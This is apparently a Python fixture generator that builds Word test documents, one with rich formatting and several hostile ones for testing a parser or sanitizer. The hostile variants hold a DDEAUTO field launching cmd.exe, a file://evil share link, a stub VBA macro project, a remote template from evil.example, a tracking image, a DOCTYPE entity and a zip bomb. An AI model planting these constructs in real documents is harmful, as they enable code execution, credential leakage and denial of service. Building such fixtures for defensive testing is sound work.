import docx, zipfile, io, sys
from docx.shared import Pt, RGBColor, Inches
from docx.oxml import parse_xml
from docx.oxml.ns import nsdecls, qn
from PIL import Image
im=Image.new('RGB',(320,180),(30,120,60)); im.save('test/fx/p.png')
d=docx.Document()
d.core_properties.author='Secret Author'
d.add_heading('Quarterly report',0); d.add_heading('Overview',1)
p=d.add_paragraph('Plain start '); r=p.add_run('bold'); r.bold=True; r=p.add_run(' and '); r=p.add_run('red italic 14pt'); r.italic=True; r.font.size=Pt(14); r.font.color.rgb=RGBColor(0xC0,0,0); p.add_run('\twith tab & <angle>.')
for t in ['First bullet','Second bullet']: d.add_paragraph(t,style='List Bullet')
for t in ['One','Two','Three']: d.add_paragraph(t,style='List Number')
d.add_picture('test/fx/p.png',width=Inches(3))
t=d.add_table(rows=3,cols=3); t.style='Table Grid'
for i in range(3):
  for j in range(3): t.cell(i,j).text=f'r{i}c{j}'
m=d.add_table(rows=3,cols=3); m.style='Light Grid Accent 1'; m.cell(0,0).merge(m.cell(0,1)).text='wide'; m.cell(1,2).merge(m.cell(2,2)).text='tall'
W=nsdecls('w')
body=d.element.body; sect=body.sectPr
def add(x): sect.addprevious(parse_xml(x))
add(f'<w:p {W}><w:bookmarkStart w:id="7" w:name="_Ref1"/><w:r><w:t>Bookmarked line</w:t></w:r><w:bookmarkEnd w:id="7"/></w:p>')
add(f'<w:p {W}><w:r><w:t xml:space="preserve">Page </w:t></w:r><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> PAGE </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r><w:r><w:t xml:space="preserve"> of many</w:t></w:r></w:p>')
add(f'<w:p {W}><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> TOC \\o "1-3" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>Overview 1</w:t></w:r></w:p>')
add(f'<w:p {W}><w:r><w:t>Details 2</w:t></w:r></w:p>')
add(f'<w:p {W}><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
add(f'<w:p {W}><w:r><w:t xml:space="preserve">Tracked </w:t></w:r><w:ins w:id="90" w:author="Zed" w:date="2026-01-01T00:00:00Z"><w:r><w:t>inserted</w:t></w:r></w:ins><w:del w:id="91" w:author="Zed" w:date="2026-01-01T00:00:00Z"><w:r><w:delText>gone</w:delText></w:r></w:del><w:r><w:t xml:space="preserve"> end</w:t></w:r></w:p>')
add(f'<w:p {W}><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>innocent text</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
add(f'<w:sdt {W}><w:sdtPr><w:alias w:val="Client"/><w:id w:val="123"/></w:sdtPr><w:sdtContent><w:p><w:r><w:t>Control text</w:t></w:r></w:p></w:sdtContent></w:sdt>')
rid=d.part.relate_to('https://example.com/a?b=1&c=2','http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink',is_external=True)
bad=d.part.relate_to('file://evil/share/x','http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink',is_external=True)
R='xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'
add(f'<w:p {W} {R}><w:r><w:t xml:space="preserve">See </w:t></w:r><w:hyperlink r:id="{rid}"><w:r><w:t>the site</w:t></w:r></w:hyperlink><w:r><w:t xml:space="preserve"> or </w:t></w:r><w:hyperlink r:id="{bad}"><w:r><w:t>share</w:t></w:r></w:hyperlink></w:p>')
d.sections[0].header.paragraphs[0].text='CONFIDENTIAL HEADER'
d.add_paragraph('Last paragraph.')
d.save('test/fx/a.docx')
# hostile: macros + remote template + remote image
zi=zipfile.ZipFile('test/fx/a.docx'); zo=zipfile.ZipFile('test/fx/evil.docm','w',zipfile.ZIP_DEFLATED)
for n in zi.namelist():
  b=zi.read(n)
  if n=='[Content_Types].xml': b=b.replace(b'wordprocessingml.document.main+xml',b'x').replace(b'application/vnd.openxmlformats-officedocument.x',b'application/vnd.ms-word.document.macroEnabled.main+xml').replace(b'</Types>',b'<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>')
  if n=='word/_rels/document.xml.rels': b=b.replace(b'</Relationships>',b'<Relationship Id="rId900" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/><Relationship Id="rId901" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="http://track.example/x.png" TargetMode="External"/></Relationships>')
  zo.writestr(n,b)
zo.writestr('word/vbaProject.bin',b'\xd0\xcf\x11\xe0MACRO')
zo.writestr('word/_rels/settings.xml.rels','<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>')
zo.close()
z=zipfile.ZipFile('test/fx/dtd.docx','w')
for n in zi.namelist():
  b=zi.read(n)
  if n=='word/document.xml': b=b.replace(b'<w:document',b'<!DOCTYPE x [<!ENTITY a "aaaa">]><w:document',1)
  z.writestr(n,b)
z.close()
z=zipfile.ZipFile('test/fx/bomb.docx','w',zipfile.ZIP_DEFLATED); z.writestr('[Content_Types].xml',b' '*200_000_000); z.close()
